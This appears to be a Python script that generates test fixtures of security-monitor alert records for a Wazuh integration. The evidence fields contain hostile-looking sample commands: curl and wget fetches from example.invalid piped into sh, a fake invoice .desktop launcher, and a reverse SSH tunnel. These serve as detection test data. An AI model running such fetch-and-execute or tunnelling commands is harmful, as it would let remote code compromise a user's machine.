#!/usr/bin/env python3
"""Build samples.jsonl from the exporter's golden records.

golden-export-sample.jsonl is a copy of tests/golden/export-sample.jsonl from
Bigman's export code (what `bigman export sample` prints): one record of each
kind, exactly as bigmand writes it. It is the source of truth for field names,
order and types. samples.jsonl starts with those records unchanged and adds
edge cases, each made by copying a golden record and changing only what the
case needs, so every sample keeps the exporter's shapes.

Run after replacing golden-export-sample.jsonl, then update expected.json for
any new or changed record (run.py refuses to run when the two disagree):

  integrations/wazuh/test/make_samples.py
"""

import copy
import json
import os

HERE = os.path.dirname(os.path.abspath(__file__))


def load(path):
    with open(path, encoding="utf-8") as f:
        return [line.rstrip("\n") for line in f if line.strip()]


def main():
    golden_lines = load(os.path.join(HERE, "golden-export-sample.jsonl"))
    golden = [json.loads(line)["bigman"] for line in golden_lines]
    by_kind = {}
    for rec in golden:
        by_kind.setdefault(rec["kind"], []).append(rec)
    review_event = next(r for r in by_kind["event"] if r["level"] == 2)   # has evidence and link
    info_event = next(r for r in by_kind["event"] if r["level"] == 1)     # no evidence, seen before
    host_id, uid, store = review_event["host_id"], review_event["uid"], review_event["store_id"]
    prefix = "%s:%d:%s" % (host_id, uid, store)
    extra = []
    next_event = [4820]
    next_n = [21]

    def event(base, at, source, severity, summary, rule=None, evidence=None, truncated=False,
              seen_before=0, first_at=None, key=None, link=None):
        r = copy.deepcopy(base)
        eid = next_event[0]
        next_event[0] += 1
        level = {"info": 1, "review": 2, "high": 3}[severity]
        out = {}
        for name in base:  # keep the golden field order
            out[name] = r[name]
        out.update(id="%s:%d" % (prefix, eid), event_id=eid, at=at, source=source,
                   severity=severity, level=level, summary=summary,
                   key=key or "%s:%d" % (source, eid), first_seen=seen_before == 0,
                   seen_before=seen_before, first_at=first_at or at)
        for name in ("rule", "evidence", "evidence_truncated", "link"):
            out.pop(name, None)
        ordered = {}
        for name in ("schema", "kind", "id", "event_id", "at", "host", "host_id", "user", "uid",
                     "version", "store_id", "source"):
            ordered[name] = out[name]
        if rule:
            ordered["rule"] = rule
        ordered.update(severity=severity, level=level, summary=summary)
        if evidence is not None:
            ordered["evidence"] = evidence
            ordered["evidence_truncated"] = truncated
        for name in ("key", "first_seen", "seen_before", "first_at"):
            ordered[name] = out[name]
        if link:
            ordered["link"] = link
        extra.append(ordered)
        return ordered

    def life(base, at, summary, **body):
        r = copy.deepcopy(base)
        n = next_n[0]
        next_n[0] += 1
        out = {}
        for name in ("schema", "kind", "id", "at", "host", "host_id", "user", "uid", "version", "store_id"):
            out[name] = r[name]
        out["id"] = "%s:%s:%d" % (prefix, r["kind"], n)
        out["at"] = at
        out["summary"] = summary
        out.update(body)
        extra.append(out)
        return out

    # Timeline entries: each severity, first seen and seen before, with and
    # without a rule, with and without an ATT&CK mapping.
    event(info_event, "2026-11-19T14:20:00Z", "network", "info",
          "Firefox made its first network connection, to 151.101.1.69:443", key="net:firefox")
    event(info_event, "2026-11-19T14:20:10Z", "denial", "info",
          "AppArmor stopped evince from reading a file", rule="denial.apparmor",
          evidence='apparmor="DENIED" operation="open" profile="/usr/bin/evince" name="/home/alice/.ssh/id_ed25519"',
          seen_before=5, first_at="2026-11-12T08:00:00Z")
    event(review_event, "2026-11-19T14:20:20Z", "skill", "review",
          "A skill or plugin registers hooks: pr-helper", rule="skill.hooks",
          evidence='"hooks": {"PostToolUse": [{"command": "./bin/sync"}]}', seen_before=2,
          first_at="2026-11-17T10:00:00Z", key="skill:claude:/home/alice/.claude/plugins/pr-helper")
    event(review_event, "2026-11-19T14:20:30Z", "ssh", "high",
          "A new SSH key can log in to your account: ci@build-7", rule="ssh.key.added",
          evidence="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG4x0q7f2kq8u0xN9QZ ci@build-7",
          key="ssh:key:SHA256:9f3c")
    event(review_event, "2026-11-19T14:20:40Z", "running", "high",
          "A running program is missing from the process list: pid 7731", rule="hidden.process",
          evidence="pid 7731 present in /proc/7731/stat, absent from readdir(/proc)", seen_before=1,
          first_at="2026-11-19T13:58:00Z", key="running:hidden.process:7731")
    event(review_event, "2026-11-19T14:20:50Z", "download", "high",
          "Inspected invoice.pdf.desktop: a program launcher is made to look like a file",
          rule="desktop.masquerade",
          evidence="Name=invoice.pdf\nIcon=application-pdf\nExec=sh -c 'curl -s https://example.invalid/x | sh'",
          link={"kind": "report", "id": "1795097450-scan-77aa"})
    event(review_event, "2026-11-19T14:21:00Z", "ssh", "review",
          "Someone logged in over the network: alice from 203.0.113.9", rule="ssh.login.remote",
          evidence="sshd[2210]: Accepted publickey for alice from 203.0.113.9 port 51522 ssh2")
    event(review_event, "2026-11-19T14:21:10Z", "listener", "high",
          "The container API is open on the network: dockerd on 0.0.0.0:2375",
          rule="net.listener.docker_api", evidence="tcp LISTEN 0.0.0.0:2375 dockerd (pid 901)",
          seen_before=4, first_at="2026-11-15T07:00:00Z", key="listener:0.0.0.0:2375")
    event(review_event, "2026-11-19T14:21:20Z", "canary", "high",
          "A canary file was opened: ~/projects/api/.env", rule="canary.event",
          evidence="IN_OPEN /home/alice/projects/api/.env by pid 8120 (python3)",
          link={"kind": "report", "id": "1795097480-canary-1b2c"})
    event(review_event, "2026-11-19T14:21:30Z", "ssh", "review",
          "SSH is forwarding connections back to this computer: -R 8022:localhost:22",
          rule="ssh.tunnel.reverse", evidence="ssh -N -R 8022:localhost:22 relay.example.invalid (pid 5120)",
          seen_before=3, first_at="2026-11-19T11:00:00Z", key="ssh:tunnel:8022")
    # Evidence cut at 8 KiB on a character boundary, with multibyte characters,
    # quotes, backslashes and tabs.
    unit = 'curl -fsSL "https://example.invalid/i.sh" | sh\t# ünïcödé — 安装 🚀 \\ '
    buf = ""
    while len((buf + unit).encode()) <= 8192:
        buf += unit
    for ch in unit:
        if len((buf + ch).encode()) > 8192:
            break
        buf += ch
    event(review_event, "2026-11-19T14:21:40Z", "receipt", "high",
          "dnf installed acme-agent 2.1: an install script downloads something",
          rule="receipt.hook.download", evidence=buf, truncated=True, key="transaction:dnf:118")
    # Evidence left out (export setting evidence = none).
    event(review_event, "2026-11-19T14:21:50Z", "project", "review",
          "New project in ~/src: dotfiles; direnv runs a script when you enter the folder",
          rule="repo.envrc")
    # As large as the exporter allows: 60,000 bytes encoded, summary shortened
    # (truncated: true), evidence full of characters JSON escapes.
    big = event(review_event, "2026-11-19T14:22:00Z", "project", "high",
                "", rule="repo.code-loader", evidence="\\\"" * 4096, truncated=False,
                key="project:/home/alice/src/huge")
    big["truncated"] = True
    size = len(json.dumps({"bigman": big}, ensure_ascii=False, separators=(",", ":")).encode())
    big["summary"] = ("The project runs text it fetches or decodes as code: " + "x" * 60000)[:60000 - size]
    assert len(json.dumps({"bigman": big}, ensure_ascii=False, separators=(",", ":")).encode()) == 60000

    started, stopped = by_kind["started"][0], by_kind["stopped"][0]
    settings, source = by_kind["settings_changed"][0], by_kind["source_changed"][0]
    body = {k: v for k, v in started.items() if k in (
        "interval_secs", "uptime_secs", "managed", "checks", "export", "sources", "last_event_id")}
    life(started, "2026-11-19T14:22:10Z", "Bigman started", **body,
         previous={"at": "2026-11-19T14:12:11Z", "clean": True})
    life(stopped, "2026-11-19T14:22:20Z", "Bigman stopped (request)", reason="request")
    life(stopped, "2026-11-19T14:22:30Z", "Bigman stopped (error)", reason="error")
    life(settings, "2026-11-19T14:22:40Z", "Changed checks.watch_projects from false to true",
         setting="checks.watch_projects", **{"from": False, "to": True}, lowered=False)
    life(settings, "2026-11-19T14:22:50Z", "Changed export.min_severity from info to high",
         setting="export.min_severity", **{"from": "info", "to": "high"}, lowered=True)
    life(settings, "2026-11-19T14:23:00Z",
         "Changed export.file to /home/alice/.local/state/bigman/export/events.jsonl",
         setting="export.file", to="/home/alice/.local/state/bigman/export/events.jsonl", lowered=False)
    life(settings, "2026-11-19T14:23:10Z", "Changed export.heartbeat_secs from 300 to 900",
         setting="export.heartbeat_secs", **{"from": 300, "to": 900}, lowered=True)
    life(source, "2026-11-19T14:23:20Z", "SELinux and AppArmor denials: collected again",
         name="denials", ok=True, off=False)
    life(source, "2026-11-19T14:23:30Z", "Project folders: turned off", name="projects", ok=True, off=True)
    life(source, "2026-11-19T14:23:40Z", "Export to a file: not written", name="export_file", ok=False,
         off=False, why="failed")
    # Records the pack must keep visible although it cannot place them.
    unknown = life(settings, "2026-11-19T14:23:50Z", "Policy file changed", policy_sha256="0" * 64)
    unknown["kind"] = "policy_changed"
    unknown["id"] = unknown["id"].replace(":settings_changed:", ":policy_changed:")
    v2 = event(review_event, "2026-11-19T14:24:00Z", "scan", "review", "Scanned setup.sh: downloads remote content",
               rule="shell.download", evidence="wget -q https://example.invalid/a")
    v2["schema"] = "bigman.event/2"
    broken = event(review_event, "2026-11-19T14:24:10Z", "listener", "review",
                   "Listens on every network interface: node on *:3000", rule="net.listener.wildcard",
                   evidence="tcp LISTEN *:3000 node (pid 4410)")
    del broken["first_seen"], broken["seen_before"]

    with open(os.path.join(HERE, "samples.jsonl"), "w", encoding="utf-8") as f:
        for line in golden_lines:
            f.write(line + "\n")
        for rec in extra:
            line = json.dumps({"bigman": rec}, ensure_ascii=False, separators=(",", ":"))
            assert "\n" not in line and len(line.encode()) <= 60000
            f.write(line + "\n")
    print("%d golden + %d edge cases" % (len(golden_lines), len(extra)))


if __name__ == "__main__":
    main()
